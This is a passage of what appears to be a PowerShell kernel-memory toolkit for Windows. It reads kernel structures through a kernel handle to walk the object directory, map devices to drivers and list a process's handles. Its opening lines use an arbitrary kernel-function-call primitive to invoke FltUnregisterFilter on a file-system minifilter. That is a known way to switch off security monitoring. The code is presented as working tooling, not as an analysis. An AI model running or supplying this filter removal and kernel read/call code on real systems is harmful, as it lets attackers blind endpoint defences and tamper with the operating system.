        $rva = Resolve-SymbolRva -BinaryPath "C:\Windows\System32\drivers\fltMgr.sys" `
                                 -FunctionName "FltUnregisterFilter"
        $funcVA = $fltBase + $rva
        Write-Host
        Write-Host "[*] FltUnregisterFilter at 0x$($funcVA.ToString('X16'))" -ForegroundColor Cyan
        Write-Host "[!] Calling FltUnregisterFilter( $($hits[0].FilterVA) ) ..." -ForegroundColor Red

        $result = Invoke-KernelFunctionAtVa -Handle $hFile -FunctionVA $funcVA -Args @([Int64]$filterVA)
        $nts = '0x{0:X8}' -f [UInt32]$result.Status.NTStatus
        Write-Host "[+] FltUnregisterFilter returned NTSTATUS: $nts" -ForegroundColor $(if ($result -eq 0) { 'Green' } else { 'Red' })
    }
}
#endregion Callback Enumeration
#region ObjectDirectory
function Parse-DriverFromDevice {
    [CmdletBinding()]
    param (
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Parameter(Mandatory)]
        [long]$DeviceBodyAddress,

        [long]$PreReadDriverObjectVA = 0
    )

    Assert-KernelHandle $Handle

    if ($PreReadDriverObjectVA -ne 0) {
        $DriverObjectVA = $PreReadDriverObjectVA
    }
    else {
        $DevHead = Invoke-VARead -Handle $Handle -VA $DeviceBodyAddress -BlockSize 0x10
        if ($null -eq $DevHead) { return $null }
        $DriverObjectVA = [BitConverter]::ToInt64($DevHead, 0x08)
    }

    $IsValidDriverPointer = ($DriverObjectVA -ne 0L -and $DriverObjectVA -lt 0L)

    if ($IsValidDriverPointer -and $script:DriverCache.ContainsKey($DriverObjectVA)) {
        $script:DriverCacheHits++
        return $script:DriverCache[$DriverObjectVA]
    }

    $DriverPath  = $null
    $ResolvedVia = $null

    if ($IsValidDriverPointer) {
        $DriverObjBuf = Invoke-VARead -Handle $Handle -VA $DriverObjectVA -BlockSize 0x50
        if ($null -ne $DriverObjBuf) {
            $DriverSectionVA   = [BitConverter]::ToInt64($DriverObjBuf, 0x28)
            $DriverExtensionVA = [BitConverter]::ToInt64($DriverObjBuf, 0x30)

            if ($DriverSectionVA -ne 0L) {
                $NamesBlk = Invoke-VARead -Handle $Handle -VA ($DriverSectionVA + 0x48) -BlockSize 0x20
                if ($null -ne $NamesBlk) {
                    $fLen = [BitConverter]::ToUInt16($NamesBlk, 0)
                    $fBuf = [BitConverter]::ToInt64($NamesBlk, 8)
                    if ($fBuf -ne 0L -and $fLen -gt 0 -and $fLen -lt 1024) {
                        $raw = Invoke-VARead -Handle $Handle -VA $fBuf -BlockSize $fLen
                        if ($null -ne $raw) {
                            try { $DriverPath = [Text.Encoding]::Unicode.GetString($raw); $ResolvedVia = 'FullDllName' }
                            catch {}
                        }
                    }

                    if ([string]::IsNullOrEmpty($DriverPath)) {
                        $bLen = [BitConverter]::ToUInt16($NamesBlk, 0x10)
                        $bBuf = [BitConverter]::ToInt64($NamesBlk, 0x18)
                        if ($bBuf -ne 0L -and $bLen -gt 0 -and $bLen -lt 1024) {
                            $raw = Invoke-VARead -Handle $Handle -VA $bBuf -BlockSize $bLen
                            if ($null -ne $raw) {
                                try { $DriverPath = [Text.Encoding]::Unicode.GetString($raw); $ResolvedVia = 'BaseDllName' }
                                catch {}
                            }
                        }
                    }
                }
            }

            if ([string]::IsNullOrEmpty($DriverPath)) {
                $dnLen = [BitConverter]::ToUInt16($DriverObjBuf, 0x38)
                $dnBuf = [BitConverter]::ToInt64($DriverObjBuf, 0x40)
                if ($dnBuf -ne 0L -and $dnLen -gt 0 -and $dnLen -lt 1024) {
                    $raw = Invoke-VARead -Handle $Handle -VA $dnBuf -BlockSize $dnLen
                    if ($null -ne $raw) {
                        try { $DriverPath = [Text.Encoding]::Unicode.GetString($raw); $ResolvedVia = 'DriverName' }
                        catch {}
                    }
                }
            }

            if ([string]::IsNullOrEmpty($DriverPath) -and $DriverExtensionVA -ne 0L) {
                $svcBlk = Invoke-VARead -Handle $Handle -VA ($DriverExtensionVA + 0x18) -BlockSize 16
                if ($null -ne $svcBlk) {
                    $sLen = [BitConverter]::ToUInt16($svcBlk, 0)
                    $sBuf = [BitConverter]::ToInt64($svcBlk, 8)
                    if ($sBuf -ne 0L -and $sLen -gt 0 -and $sLen -lt 1024) {
                        $raw = Invoke-VARead -Handle $Handle -VA $sBuf -BlockSize $sLen
                        if ($null -ne $raw) {
                            try {
                                $svc = [Text.Encoding]::Unicode.GetString($raw)
                                $DriverPath  = "-> SymLink: $svc"
                                $ResolvedVia = 'ServiceKeyName'
                            }
                            catch {}
                        }
                    }
                }
            }

            Write-Verbose ("DriverObject=0x{0:X} Section=0x{1:X} Extension=0x{2:X} ResolvedVia={3}" -f `
                $DriverObjectVA, $DriverSectionVA, $DriverExtensionVA, $(if ($ResolvedVia) { $ResolvedVia } else { '<none>' }))
        }
    }

    if (-not $IsValidDriverPointer -or [string]::IsNullOrEmpty($DriverPath)) {
        $lnkBlk = Invoke-VARead -Handle $Handle -VA ($DeviceBodyAddress + 0x08) -BlockSize 16
        if ($null -ne $lnkBlk) {
            $lLen = [BitConverter]::ToUInt16($lnkBlk, 0)
            $lBuf = [BitConverter]::ToInt64($lnkBlk, 8)
            if ($lBuf -ne 0L -and $lLen -gt 0 -and $lLen -lt 1024) {
                $raw = Invoke-VARead -Handle $Handle -VA $lBuf -BlockSize $lLen
                if ($null -ne $raw) {
                    try {
                        $TargetPath = [Text.Encoding]::Unicode.GetString($raw)
                        $lastSlash  = $TargetPath.LastIndexOf('\')
                        $TargetName = if ($lastSlash -ge 0) { $TargetPath.Substring($lastSlash + 1) } else { $TargetPath }
                        return @{
                            Address  = $DeviceBodyAddress
                            Name     = "-> SymLink: $TargetName"
                            FullName = "-> SymLink: $TargetPath"
                        }
                    }
                    catch {}
                }
            }
        }
    }

    if ([string]::IsNullOrEmpty($DriverPath)) {
        $DriverPath = "<Unknown Path>"
    }

    $lastSlash  = $DriverPath.LastIndexOf('\')
    $DriverName = if ($lastSlash -ge 0) { $DriverPath.Substring($lastSlash + 1) } else { $DriverPath }

    $result = @{
        Address  = $DriverObjectVA
        Name     = $DriverName
        FullName = $DriverPath
    }

    if ($IsValidDriverPointer) {
        $script:DriverCache[$DriverObjectVA] = $result
    }

    return $result
}
function Parse-ObjectDirectory {
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [long]$DirAddress = 0,
        [string]$ParentPath = "\",
        [int]$IndentLevel = 0,
        [switch]$AsObject,
        [string]$FilterPath
    )

    Assert-KernelHandle $Handle

    if ($IndentLevel -eq 0) {
        $script:VisitedDirectories = [System.Collections.Generic.HashSet[long]]::new()
        $script:DriverCache        = @{}
        $script:DriverCacheHits    = 0

        $script:KnownDirs = [System.Collections.Generic.HashSet[string]]::new(
            [string[]]@("\Device", "\Driver", "\GLOBAL??", "\REGISTRY", "\ObjectTypes", "\Security", "\Callback", "\Sessions"),
            [System.StringComparer]::OrdinalIgnoreCase
        )

        $ntMod      = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
        $KernelBase = [Int64]$ntMod.ImageBase
        $ObpRootRva = [Int64](Resolve-SymbolRva -BinaryPath "C:\Windows\System32\ntoskrnl.exe" -FunctionName "ObpRootDirectoryObject")

        $RootDirectoryAddress = Invoke-VARead -Handle $Handle -VA ($KernelBase + $ObpRootRva) -AsLong
        if ($null -eq $RootDirectoryAddress -or $RootDirectoryAddress -eq 0L) {
            Write-Error "Could not read Root Directory address!"
            return
        }
        $DirAddress = $RootDirectoryAddress
    }

    if ($script:VisitedDirectories.Contains($DirAddress)) {
        return
    }
    $script:VisitedDirectories.Add($DirAddress) | Out-Null

    $Indent         = "  " * $IndentLevel
    $CollectedItems = [System.Collections.Generic.List[PSCustomObject]]::new()
    $IsDeviceParent = ($ParentPath -eq "\Device")

    $DirectoryBucketsBytes = Invoke-VARead -Handle $Handle -VA $DirAddress -BlockSize 296
    if ($null -eq $DirectoryBucketsBytes) {
        return
    }

    for ($BucketIndex = 0; $BucketIndex -lt 37; $BucketIndex++) {
        $EntryAddress = [BitConverter]::ToInt64($DirectoryBucketsBytes, ($BucketIndex * 8))
        if ($EntryAddress -eq 0L) { continue }

        $ChainTracker = [System.Collections.Generic.HashSet[long]]::new()

        while ($EntryAddress -ne 0L) {
            if ($ChainTracker.Contains($EntryAddress)) {
                if (-not $AsObject) {
                    Write-Host ("{0,-8} | [LOOP DETECTED] Entry 0x{1:X16} pointed back to itself! Breaking." -f $BucketIndex, $EntryAddress) -ForegroundColor DarkYellow
                }
                break
            }
            $ChainTracker.Add($EntryAddress) | Out-Null

            $EntryBytes = Invoke-VARead -Handle $Handle -VA $EntryAddress -BlockSize 16
            if ($null -eq $EntryBytes) {
                if (-not $AsObject) {
                    Write-Host ("{0,-8} | [FAULT] Read failed at Entry 0x{1:X16}" -f $BucketIndex, $EntryAddress) -ForegroundColor Red
                }
                break
            }

            $ChainLink      = [BitConverter]::ToInt64($EntryBytes, 0)
            $ObjectBody     = [BitConverter]::ToInt64($EntryBytes, 8)
            $ObjectHeaderVA = $ObjectBody - 0x30

            $BulkStartVA = $ObjectHeaderVA - 0x40
            $BulkBytes   = Invoke-VARead -Handle $Handle -VA $BulkStartVA -BlockSize 0x80

            if ($null -eq $BulkBytes) {
                $HexEntry = "0x{0:X16}" -f $EntryAddress
                $HexBody  = "0x{0:X16}" -f $ObjectBody
                if (-not $AsObject) {
                    Write-Host ("{0,-8} | {1,-18} | {2,-18} | {3}" -f $BucketIndex, $HexEntry, $HexBody, ($Indent + "<Page Fault / Unreadable Header>")) -ForegroundColor Red
                }
                $EntryAddress = $ChainLink
                continue
            }

            $InfoMask   = $BulkBytes[0x5B]
            $ObjectName = ""
            $Offset     = 0
            if (($InfoMask -band 0x01) -ne 0) { $Offset += 0x20 }

            if (($InfoMask -band 0x02) -ne 0) {
                $Offset += 0x20
                $NameInfoBufferIndex = 0x40 - $Offset
                $NameLength   = [BitConverter]::ToUInt16($BulkBytes, $NameInfoBufferIndex + 8)
                $NameBufferVA = [BitConverter]::ToInt64($BulkBytes, $NameInfoBufferIndex + 16)

                if ($NameBufferVA -ne 0L -and $NameLength -gt 0) {
                    $ReadLength  = [System.Math]::Min($NameLength, 512)
                    $StringBytes = Invoke-VARead -Handle $Handle -VA $NameBufferVA -BlockSize $ReadLength
                    if ($null -ne $StringBytes) {
                        $ObjectName = [System.Text.Encoding]::Unicode.GetString($StringBytes)
                    }
                    else {
                        $ObjectName = "<Unreadable Name Buffer>"
                    }
                }
                else {
                    $ObjectName = "<Unnamed>"
                }
            }
            else {
                $ObjectName = "<No NameInfo>"
            }

            $CurrentPath = if ($ParentPath -eq "\") { "\$ObjectName" } else { "$ParentPath\$ObjectName" }

            $MatchesFilter = $true
            if ($FilterPath) {
                $MatchesFilter = $CurrentPath.StartsWith($FilterPath, [System.StringComparison]::OrdinalIgnoreCase) -or
                                 $FilterPath.StartsWith($CurrentPath, [System.StringComparison]::OrdinalIgnoreCase)
            }

            if (-not $MatchesFilter) {
                $EntryAddress = $ChainLink
                continue
            }

            $HexEntry = "0x{0:X16}" -f $EntryAddress
            $HexBody  = "0x{0:X16}" -f $ObjectBody

            $IsDirectory = ($script:KnownDirs.Contains($CurrentPath) -and $CurrentPath -ne "\REGISTRY") -or
                           ($ObjectName -eq "Sessions")

            $PreDriverObjVA = 0L
            if ($IsDeviceParent -and $BulkBytes.Length -ge 0x80) {
                $PreDriverObjVA = [BitConverter]::ToInt64($BulkBytes, 0x78)
            }

            if ($AsObject) {
                $Item = [PSCustomObject]@{
                    BucketIndex   = $BucketIndex
                    EntryAddress  = $HexEntry
                    BodyAddress   = $HexBody
                    Name          = $ObjectName
                    FullPath      = $CurrentPath
                    Type          = if ($IsDirectory) { "Directory" } else { "Object" }
                    DriverDetails = $null
                    Children      = $null
                }

                if ($IsDeviceParent) {
                    $Item.DriverDetails = Parse-DriverFromDevice -Handle $Handle -DeviceBodyAddress $ObjectBody -PreReadDriverObjectVA $PreDriverObjVA
                }

                if ($IsDirectory) {
                    $Item.Children = Parse-ObjectDirectory -Handle $Handle -DirAddress $ObjectBody -ParentPath $CurrentPath -IndentLevel ($IndentLevel + 1) -AsObject -FilterPath $FilterPath
                }

                $CollectedItems.Add($Item)
            }
            else {
                if ($IsDirectory) {
                    Write-Host ("{0,-2} | {1,-18} | {2,-18} | {3}" -f $BucketIndex, $HexEntry, $HexBody, ($Indent + $CurrentPath + " [DIR]")) -ForegroundColor Cyan
                    Parse-ObjectDirectory -Handle $Handle -DirAddress $ObjectBody -ParentPath $CurrentPath -IndentLevel ($IndentLevel + 1) -FilterPath $FilterPath
                }
                else {
                    if ($IsDeviceParent) {
                        $DriverInfo = Parse-DriverFromDevice -Handle $Handle -DeviceBodyAddress $ObjectBody -PreReadDriverObjectVA $PreDriverObjVA
                        if ($null -ne $DriverInfo) {
                            $DriverOutput = " -> Driver: $($DriverInfo.Name), $($DriverInfo.FullName)"
                            Write-Host ("{0,-2} | {1,-18} | {2,-18} | {3}" -f $BucketIndex, $HexEntry, $HexBody, ($Indent + $CurrentPath + $DriverOutput)) -ForegroundColor Green
                        }
                        else {
                            Write-Host ("{0,-2} | {1,-18} | {2,-18} | {3}" -f $BucketIndex, $HexEntry, $HexBody, ($Indent + $CurrentPath)) -ForegroundColor Yellow
                        }
                    }
                    else {
                        Write-Host ("{0,-2} | {1,-18} | {2,-18} | {3}" -f $BucketIndex, $HexEntry, $HexBody, ($Indent + $CurrentPath)) -ForegroundColor Yellow
                    }
                }
            }

            $EntryAddress = $ChainLink
        }
    }

    if ($IndentLevel -eq 0) {
        Write-Verbose "Driver cache: $($script:DriverCache.Count) unique drivers resolved, $($script:DriverCacheHits) cache hits avoided"
    }

    if ($AsObject) {
        return $CollectedItems.ToArray()
    }
}
#endregion
#region Handles
function Enum-ProcessHandles {
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,
        [Parameter(Mandatory)]
        [int]$ProcessId,
        [switch]$IncludeObjectInfo,
        [switch]$IncludeBodyFields,
        [switch]$Raw
    )

    # __int64 __fastcall ObGetObjectType(__int64 a1)
    # __int64 __fastcall ObpReferenceObjectByHandleWithTag

    $ntMod = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
    $ntBase = [Int64]$ntMod.ImageBase

    $obCookieVa         = [long]$ntBase + [long](Resolve-SymbolRva -FunctionName 'ObHeaderCookie')
    $ObTypeIndexTableVa = [long]$ntBase + [long](Resolve-SymbolRva -FunctionName 'ObTypeIndexTable')
    $obInfoMaskTblVa    = [long]$ntBase + [long](Resolve-SymbolRva -FunctionName 'ObpInfoMaskToOffset')
    $HeaderCookie       = [int](Invoke-VARead -Handle $Handle -VA $obCookieVa -BlockSize 1)[0]
    $infoMaskTable      = Invoke-VARead -Handle $Handle -VA $obInfoMaskTblVa -BlockSize 128

    if (-not ([PSTypeName]'ProcessAccess').Type) {
        Add-Type -TypeDefinition @'
using System;
[Flags]
public enum ProcessAccess : int {
    Terminate        = 0x0001,
    CreateThread     = 0x0002,
    VMOperation      = 0x0008,
    VMRead           = 0x0010,
    VMWrite          = 0x0020,
    DupHandle        = 0x0040,
    SetInformation   = 0x0200,
    QueryInformation = 0x0400,
    Delete           = 0x00010000,
    ReadControl      = 0x00020000,
    WriteDac         = 0x00040000,
    WriteOwner       = 0x00080000,
    Synchronize      = 0x00100000,
    StandardRights   = 0x000F0000,
    AllAccess        = 0x001F0003
}
'@ | Out-Null
    }

    $eProc = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId |
        Select-Object -ExpandProperty EprocessAddress
    if (-not $eProc) { throw "Failed to resolve _EPROCESS for PID $ProcessId." }

    $offObjRow = Resolve-StructInfo -TypeName '_EPROCESS'     -NoLog | ? Name -eq 'ObjectTable' | Select-Object -Last 1
    $offTblRow = Resolve-StructInfo -TypeName '_HANDLE_TABLE' -NoLog | ? Name -eq 'TableCode'   | Select-Object -Last 1
    if ($null -eq $offObjRow -or $null -eq $offTblRow) { throw "Missing ObjectTable or TableCode offset." }

    $offObjectTable = [long]$offObjRow.Offset
    $offTableCode   = [long]$offTblRow.Offset

    $offPtrCnt  = [long]0x00
    $offHndCnt  = [long]0x08
    $offTypeIdx = [long]0x18
    $offInfoMsk = [long]0x1A
    $offFlags   = [long]0x1B
    $offBody    = [long]0x30

    $hdrFields = Resolve-StructInfo -TypeName '_OBJECT_HEADER' -NoLog
    if ($hdrFields) {
        foreach ($row in $hdrFields) {
            if ($null -eq $row.Offset) { continue }
            switch ($row.Name) {
                'PointerCount' { $offPtrCnt  = [long]$row.Offset }
                'HandleCount'  { $offHndCnt  = [long]$row.Offset }
                'TypeIndex'    { $offTypeIdx = [long]$row.Offset }
                'InfoMask'     { $offInfoMsk = [long]$row.Offset }
                'Flags'        { $offFlags   = [long]$row.Offset }
                'Body'         { $offBody    = [long]$row.Offset }
            }
        }
    }

    $offObjTypeName = 0x18
    $objTypeNameRow = Resolve-StructInfo -TypeName '_OBJECT_TYPE' -NoLog | ? Name -eq 'Name' | Select-Object -Last 1
    if ($objTypeNameRow -and $null -ne $objTypeNameRow.Offset) { $offObjTypeName = [int]$objTypeNameRow.Offset }

    $offNameInfoName = 0x08
    $nameInfoRow = Resolve-StructInfo -TypeName '_OBJECT_HEADER_NAME_INFO' -NoLog | ? Name -eq 'Name' | Select-Object -Last 1
    if ($nameInfoRow -and $null -ne $nameInfoRow.Offset) { $offNameInfoName = [int]$nameInfoRow.Offset }

    $offMap = @{}
    foreach ($t in @(
        '_FILE_OBJECT', '_DEVICE_OBJECT', '_DRIVER_OBJECT', '_EPROCESS',
        '_ETHREAD', '_SECTION', '_CM_KEY_BODY', '_OBJECT_SYMBOLIC_LINK',
        '_CM_KEY_CONTROL_BLOCK', '_CM_NAME_CONTROL_BLOCK', '_CLIENT_ID'
    )) {
        $rows = Resolve-StructInfo -TypeName $t -NoLog
        $offMap[$t] = @{}
        foreach ($r in $rows) {
            if ($r.Name -and -not $offMap[$t].ContainsKey($r.Name) -and $null -ne $r.Offset) {
                $offMap[$t][$r.Name] = [int]$r.Offset
            }
        }
    }

    $handleTable = [long](Invoke-VARead -Handle $Handle -VA ([long]$eProc + $offObjectTable) -AsLong)
    if ($handleTable -eq 0) { throw "ObjectTable is null for PID $ProcessId." }

    $tableCode = [long](Invoke-VARead -Handle $Handle -VA ($handleTable + $offTableCode) -AsLong)
    $level     = $tableCode -band 0x3
    $baseVa    = $tableCode -band (-bnot 0x7)
    if ($baseVa -eq 0) { throw "TableCode base VA is 0 for PID $ProcessId." }

    $leafTables = switch ($level) {
        0 { @($baseVa) }
        1 {
            [byte[]]$raw = Invoke-VARead -Handle $Handle -VA $baseVa -BlockSize 4096
            if ($raw -and $raw.Length -eq 4096) {
                for ($i = 0; $i -lt 512; $i++) {
                    $ptr = [BitConverter]::ToInt64($raw, $i * 8)
                    if ($ptr -ne 0) { $ptr }
                }
            }
        }
        2 {
            $rawL2 = Invoke-VARead -Handle $Handle -VA $baseVa -BlockSize 4096
            if ($rawL2 -and $rawL2.Length -eq 4096) {
                for ($i = 0; $i -lt 512; $i++) {
                    $l1 = [BitConverter]::ToInt64($rawL2, $i * 8)
                    if ($l1 -eq 0) { continue }
                    $rawL1 = Invoke-VARead -Handle $Handle -VA $l1 -BlockSize 4096
                    if (-not $rawL1 -or $rawL1.Length -ne 4096) { continue }
                    for ($j = 0; $j -lt 512; $j++) {
                        $ptr = [BitConverter]::ToInt64($rawL1, $j * 8)
                        if ($ptr -ne 0) { $ptr }
                    }
                }
            }
        }
        default { throw "Unsupported TableCode level: $level" }
    }

    $leafList      = @($leafTables)
    $results       = [System.Collections.Generic.List[object]]::new()
    $accessMask25  = [long]0x1FFFFFF
    $hdrReadSize   = [int]($offBody + 8)
    $cookieByte    = $HeaderCookie -band 0xFF
    $mask48        = ([long]-1) -shl 47
    $mask57        = ([long]-1) -shl 56
    $typeNameCache = @{}

    $accessMap = foreach ($name in [Enum]::GetNames([ProcessAccess])) {
        $val = [long][ProcessAccess]$name
        if ($val -ne 0) { [pscustomobject]@{ Name = $name; Mask = $val } }
    }

    $readUStr = {
        param([long]$Va)
        if ($Va -eq 0) { return $null }
        $us = Invoke-VARead -Handle $Handle -VA $Va -BlockSize 16
        if (-not $us -or $us.Length -lt 16) { return $null }
        $uLen = [BitConverter]::ToUInt16($us, 0)
        $uPtr = [BitConverter]::ToInt64($us, 8)
        if ($uLen -le 0 -or $uLen -gt 0x4000 -or $uPtr -eq 0) { return $null }
        $sb = Invoke-VARead -Handle $Handle -VA $uPtr -BlockSize ([int]$uLen)
        if (-not $sb) { return $null }
        [System.Text.Encoding]::Unicode.GetString($sb, 0, [Math]::Min($sb.Length, [int]$uLen))
    }

    $getOff = {
        param([string]$Struct, [string]$Field, [int]$Fallback)
        if ($offMap.ContainsKey($Struct) -and $offMap[$Struct].ContainsKey($Field)) {
            return [int]$offMap[$Struct][$Field]
        }
        return $Fallback
    }

    $cidPidOff      = & $getOff '_CLIENT_ID'             'UniqueProcess' 0
    $cidTidOff      = & $getOff '_CLIENT_ID'             'UniqueThread'  8
    $kcbParentOff   = & $getOff '_CM_KEY_CONTROL_BLOCK'  'ParentKcb'     0x48
    $kcbNameBlkOff  = & $getOff '_CM_KEY_CONTROL_BLOCK'  'NameBlock'     0x50
    $ncbNameLenOff  = & $getOff '_CM_NAME_CONTROL_BLOCK' 'NameLength'    0x18
    $ncbNameOff     = & $getOff '_CM_NAME_CONTROL_BLOCK' 'Name'          0x1A
    $ncbMinHdrSize  = [Math]::Max(($ncbNameLenOff + 2), ($ncbNameOff + 2))

    for ($leafIdx = 0; $leafIdx -lt $leafList.Count; $leafIdx++) {
        $leafVa = ([long]$leafList[$leafIdx]) -band (-bnot 0x7)
        if ($leafVa -eq 0) { continue }

        $buf = Invoke-VARead -Handle $Handle -VA $leafVa -BlockSize 4096
        if (-not $buf -or $buf.Length -ne 4096) { continue }

        for ($slot = 0; $slot -lt 256; $slot++) {
            $off  = $slot * 16
            $low  = [BitConverter]::ToInt64($buf, $off)
            $high = [BitConverter]::ToInt64($buf, $off + 8)
            if (($low -eq 0 -and $high -eq 0) -or ($low -band 1) -eq 0) { continue }

            $accessFlag   = $high -band $accessMask25
            $accessString = @(
                foreach ($m in $accessMap) {
                    if (($accessFlag -band $m.Mask) -eq $m.Mask) { $m.Name }
                }
            )
            $handleVal = [long](($leafIdx * 1024) + ($slot * 4))

            $objStatus      = 'Skipped'
            $hdrVaHex       = $null
            $bodyVaHex      = $null
            $pointerCount   = $null
            $handleCount    = $null
            $rawTypeIndex   = $null
            $decodedTypeIdx = $null
            $objectTypeName = $null
            $infoMask       = $null
            $flags          = $null
            $objectName     = $null
            $bodyDetail     = $null

            if ($IncludeObjectInfo) {
                $hdrVa     = ($low -shr 16) -band (-bnot 0xFL)
                $isCanon48 = ($hdrVa -lt 0) -and (($hdrVa -band $mask48) -eq $mask48)
                $isCanon57 = ($hdrVa -lt 0) -and (($hdrVa -band $mask57) -eq $mask57)

                if ($isCanon48 -or $isCanon57) {
                    $hdrBuf = Invoke-VARead -Handle $Handle -VA $hdrVa -BlockSize $hdrReadSize
                    if ($hdrBuf -and $hdrBuf.Length -ge ([int]$offTypeIdx + 1)) {
                        $bodyVa         = $hdrVa + $offBody
                        $hdrVaHex       = '0x{0:X16}' -f $hdrVa
                        $bodyVaHex      = '0x{0:X16}' -f $bodyVa
                        $pointerCount   = [BitConverter]::ToInt64($hdrBuf, [int]$offPtrCnt)
                        $handleCount    = [BitConverter]::ToInt64($hdrBuf, [int]$offHndCnt)
                        $rawTypeIndex   = [int]$hdrBuf[[int]$offTypeIdx]
                        $hdrMix         = [int](($hdrVa -shr 8) -band 0xFF)
                        $decodedTypeIdx = ($cookieByte -bxor $rawTypeIndex -bxor $hdrMix) -band 0xFF
                        $infoMask       = [int]$hdrBuf[[int]$offInfoMsk]
                        $flags          = [int]$hdrBuf[[int]$offFlags]
                        $objStatus      = 'Read'

                        if ($ObTypeIndexTableVa -ne 0) {
                            if (-not $typeNameCache.ContainsKey($decodedTypeIdx)) {
                                $typePtr = [long](Invoke-VARead -Handle $Handle -VA ($ObTypeIndexTableVa + ($decodedTypeIdx * 8)) -AsLong)
                                $tName = $null
                                if ($typePtr -ne 0) {
                                    $tName = & $readUStr ($typePtr + $offObjTypeName)
                                }
                                $typeNameCache[$decodedTypeIdx] = $tName
                            }
                            $objectTypeName = $typeNameCache[$decodedTypeIdx]
                        }

                        if ($IncludeBodyFields -and $objectTypeName) {
                            switch ($objectTypeName) {
                                'File' {
                                    $fnOff = & $getOff '_FILE_OBJECT' 'FileName' 0x58
                                    $bodyDetail = & $readUStr ($bodyVa + $fnOff)

                                    if ([string]::IsNullOrEmpty($bodyDetail)) {
                                        $devOff = & $getOff '_FILE_OBJECT' 'DeviceObject' 0x8
                                        $drvOff = & $getOff '_DEVICE_OBJECT' 'DriverObject' 0x8
                                        $dnOff  = & $getOff '_DRIVER_OBJECT' 'DriverName' 0x18
                                        $devVa  = [long](Invoke-VARead -Handle $Handle -VA ($bodyVa + $devOff) -AsLong)
                                        $drvVa  = if ($devVa -ne 0) { [long](Invoke-VARead -Handle $Handle -VA ($devVa + $drvOff) -AsLong) } else { 0 }
                                        if ($drvVa -ne 0) {
                                            $drvName = & $readUStr ($drvVa + $dnOff)
                                            if ($drvName) { $bodyDetail = "Driver:$drvName" }
                                        }
                                    }
                                }
                                'Process' {
                                    $imgOff = & $getOff '_EPROCESS' 'ImageFileName' 0x5A8
                                    $imgBuf = Invoke-VARead -Handle $Handle -VA ($bodyVa + $imgOff) -BlockSize 15
                                    if ($imgBuf) { $bodyDetail = ([System.Text.Encoding]::ASCII.GetString($imgBuf)).TrimEnd("`0") }
                                }
                                'Thread' {
                                    $cidOff = & $getOff '_ETHREAD' 'Cid' 0x478
                                    $cb = Invoke-VARead -Handle $Handle -VA ($bodyVa + $cidOff) -BlockSize 16
                                    if ($cb -and $cb.Length -ge 16) {
                                        $pidVal = [BitConverter]::ToInt64($cb, $cidPidOff)
                                        $tidVal = [BitConverter]::ToInt64($cb, $cidTidOff)
                                        $bodyDetail = "PID=$pidVal TID=$tidVal"
                                    }
                                }
                                'Section' {
                                    $szOff = & $getOff '_SECTION' 'SizeOfSection' 0x30
                                    $sb = Invoke-VARead -Handle $Handle -VA ($bodyVa + $szOff) -BlockSize 8
                                    if ($sb -and $sb.Length -ge 8) {
                                        $bodyDetail = 'Size=0x{0:X}' -f [BitConverter]::ToInt64($sb, 0)
                                    }
                                }
                                'Key' {
                                    $kcbOff = & $getOff '_CM_KEY_BODY' 'KeyControlBlock' 0x8
                                    $kcbVa  = [long](Invoke-VARead -Handle $Handle -VA ($bodyVa + $kcbOff) -AsLong)
                                    if ($kcbVa -ne 0) {
                                        $parts = New-Object System.Collections.Generic.List[string]
                                        $curKcb = $kcbVa
                                        $depth = 0
                                        while ($curKcb -ne 0 -and $depth -lt 32) {
                                            $ncbVa = [long](Invoke-VARead -Handle $Handle -VA ($curKcb + $kcbNameBlkOff) -AsLong)
                                            if ($ncbVa -ne 0) {
                                                $hdr = Invoke-VARead -Handle $Handle -VA $ncbVa -BlockSize $ncbMinHdrSize
                                                if ($hdr -and $hdr.Length -ge ($ncbNameLenOff + 2)) {
                                                    $compressed = ([BitConverter]::ToUInt32($hdr, 0) -band 1) -ne 0
                                                    $nameLen    = [BitConverter]::ToUInt16($hdr, $ncbNameLenOff)
                                                    if ($nameLen -gt 0 -and $nameLen -le 0x200) {
                                                        $nb = Invoke-VARead -Handle $Handle -VA ($ncbVa + $ncbNameOff) -BlockSize $nameLen
                                                        if ($nb) {
                                                            $seg = if ($compressed) {
                                                                [System.Text.Encoding]::ASCII.GetString($nb)
                                                            } else {
                                                                [System.Text.Encoding]::Unicode.GetString($nb)
                                                            }
                                                            $parts.Add($seg)
                                                        }
                                                    }
                                                }
                                            }
                                            $curKcb = [long](Invoke-VARead -Handle $Handle -VA ($curKcb + $kcbParentOff) -AsLong)
                                            $depth++
                                        }
                                        if ($parts.Count -gt 0) {
                                            $arr = $parts.ToArray()
                                            [array]::Reverse($arr)
                                            $bodyDetail = ($arr -join '\')
                                        } else {
                                            $bodyDetail = 'KCB=0x{0:X16}' -f $kcbVa
                                        }
                                    }
                                }
                                'SymbolicLink' {
                                    $ltOff = & $getOff '_OBJECT_SYMBOLIC_LINK' 'LinkTarget' 0x8
                                    $bodyDetail = & $readUStr ($bodyVa + $ltOff)
                                }
                                default {
                                    $bodyDetail = if ($objectName) { "Name=$objectName" } else { 'Body=0x{0:X16}' -f $bodyVa }
                                }
                            }
                        }
                    } else {
                        $objStatus = 'ReadFailed'
                    }
                } else {
                    $objStatus = 'NonCanonical'
                }
            }

            $accessText = ($accessString -join ',')
            $refsText   = if ($null -ne $pointerCount -or $null -ne $handleCount) { "$pointerCount/$handleCount" } else { $null }

            $row = [pscustomobject]@{
                Handle     = [int64]$handleVal
                Type       = $objectTypeName
                Access     = $accessText
                Refs       = $refsText
                Detail     = $bodyDetail
                ObjectBody = $bodyVaHex
                Status     = $objStatus
            }

            if ($Raw) {
                $row | Add-Member -NotePropertyMembers @{
                    LeafIdx          = $leafIdx
                    Slot             = $slot
                    Low              = '0x{0:X16}' -f $low
                    High             = '0x{0:X16}' -f $high
                    Bit0             = ($low -band 1)
                    Access32         = '0x{0:X}' -f $accessFlag
                    ObjectHeader     = $hdrVaHex
                    PointerCount     = $pointerCount
                    HandleCount      = $handleCount
                    RawTypeIndex     = $rawTypeIndex
                    DecodedTypeIndex = $decodedTypeIdx
                    InfoMask         = $infoMask
                    Flags            = $flags
                }
            }

            $results.Add($row)
        }
    }

    return $results.ToArray()
}
#endregion
#region Firmware
if (-not ([System.Management.Automation.PSTypeName]'Fw').Type) {
